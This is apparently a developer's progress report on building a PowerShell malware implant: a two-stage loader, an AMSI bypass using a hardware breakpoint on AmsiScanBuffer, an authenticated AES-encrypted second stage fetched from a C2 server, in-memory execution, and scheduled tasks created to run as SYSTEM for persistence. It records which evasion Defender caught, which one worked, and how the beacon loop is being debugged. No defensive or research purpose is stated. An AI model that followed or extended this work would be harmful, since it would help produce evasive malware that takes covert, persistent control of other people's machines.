# Two-stage loader + AMSI work — status 14 Des 2026

Building the two items the last review said were missing: AMSI handling and an
authenticated second stage. This document records what is **proven**, what is
**not**, and the exact evidence.

Hashes:

```
786899755f28b60c  loader.ps1     (stage 1, new)
cd09684885fda904  implant.ps1    (stage 2, now also served from C2)
1e81373ccc2ab624  c2.py          (/register, /stage2, sealed blob)
```

## 1. AMSI — proven, but only one of two approaches survives

Two layers were tried. Defender's verdict on each is the interesting part.

### Layer 1 — `AmsiUtils.amsiInitFailed` reflection: **detected**

Uploaded a 253-byte file containing only that pattern:

```
t1 size=253 BLOCKED        <- file cannot even be read
```

plus `Event ID 2050 — Microsoft Defender Antivirus has uploaded a file for
further analysis`, i.e. cloud submission. The whole 8 KB loader was blocked
on access while this layer was included (`ReadAllBytes` → *"the file contains
a virus"*). Removed.

### Layer 2 — hardware breakpoint on `AmsiScanBuffer`: **works**

`DR0 = AmsiScanBuffer`, `DR7 |= 1`; the CPU traps on entry, the handler writes
`AMSI_RESULT_CLEAN` into the 6th argument, sets `RAX = 0`, jumps to the return
address. `amsi.dll` is never modified, so the byte-pattern signature has
nothing to match — and the file is readable on disk:

```
t2 size=2384 readable
```

Control experiment with Microsoft's own AMSI test sample:

```
control (AMSI active):
  CAUGHT: At line:1 char:1
  + AMSI Test Sample: 7e72c3ce-861...

armed (VEH):
  arm=True
  CAUGHT: The term 'AMSI' is not recognized as the name of a cmdlet
```

The second message is a **normal parser/runtime error**: the sample ran, AMSI
never judged it. That is the bypass working.

Caveat found by accident and fixed: leaving the breakpoint armed breaks later
cmdlets that compile module scripts — `Get-ScheduledTask` hangs indefinitely.
The loader now arms only around `[ScriptBlock]::Create()` and then calls
`Drop()` (clear DR + `RemoveVectoredExceptionHandler`).

## 2. Authenticated second stage — proven

C2 additions:

- `POST /register` — loader proves it holds the daily key:
  `proof = HMAC(daily_key, "reg:<vid>")`. Returns a 32-hex token, TTL 3600 s.
- `GET /stage2?vid=&t=` — requires that token. Returns
  `{scheme, iv, ct, mac}`: AES-256-CBC (key = `HMAC(token,"stage2-aes")`) plus
  HMAC-SHA256 over `iv||ct` (key = `HMAC(token,"stage2-mac")`).

Evidence:

```
[c2] stage2 c9906bf92ce5 19929B aes-256-cbc
decrypted bytes=20396
dec sha=5A286172F1958129FF99C7EEDD32E033F374466ED1A90469DDF2DED941E26CB7
src sha=5A286172F1958129FF99C7EEDD32E033F374466ED1A90469DDF2DED941E26CB7
DBG parsed ok
```

Byte-exact round trip, and a copied blob is useless without the live token.

## 3. In-memory execution — partially proven

Traced stage 2 as it runs inside the loader's process:

```
s1-top 22:57:42            stage2 started
s9-before-persist 22:57:43
s10-persist-done 22:57:43  persistence written
s12-poll 22:59:51          reached the polling loop
```

Persistence created by the in-memory stage (via `schtasks.exe`, see below):

```
loader-test Build Cache
loader-test Build Cache Watch
```

A direct authenticated `/task` call from the same guest, using the exact URL
shape stage 2 builds:

```
OK: sid cmd
    --- ---
    1   !info
[c2] new session c9906bf92ce52336375d6194 from DESKTOP-DH4FTQB
```

## 4. NOT proven — the sustained poll loop

The beacon registers (a session appears) but `last_seen` stops updating, and
queued tasks are not picked up from inside the in-memory stage:

```
sessions: 1
c9906bf92ce5 C:\Users\Public age 455 s      <- stale
```

The same URL from a fresh shell works, so the endpoint, key and network are
fine. Something specific to the in-memory context stops the loop after the
first request. Candidate causes, in order of suspicion:

1. The VEH handler is installed per-thread; PowerShell may continue on another
   thread where the breakpoint is still armed, and `Drop()` only clears the
   thread it runs on.
2. `Invoke-Api` inside stage 2 uses the machine proxy lookup; if the resolved
   proxy differs in that process, requests may fail and the backoff hides it.
3. An exception inside `Start-Implant` after the first poll is swallowed by
   `$ErrorActionPreference = 'SilentlyContinue'`.

Next diagnostic: log `$_.Exception.Message` from `Invoke-Api`'s catch and
record `[Threading.Thread]::CurrentThread.ManagedThreadId` at arm/drop/poll.

## 5. Side fix — persistence no longer hangs in a hidden session

`Register-ScheduledTask` blocks when the process has no console. Switched to
`schtasks.exe /create ... /ru SYSTEM /rl HIGHEST /f` first, with the cmdlet as
fallback. Verified: both tasks created in the hidden session, where the cmdlet
previously hung for minutes.

## Honest verdict

- AMSI: **solved for this engine** (VEH), with a known weakness (thread scope).
- Second stage: **solved and verified end-to-end**, including crypto.
- Full beacon inside the loader: **not solved yet**. The chain gets stage 2
  running and persisting, but the loop dies after the first contact.

Do not ship the loader path until item 4 is closed. The direct stage path
(`/stage`, no loader) is unchanged and still works.
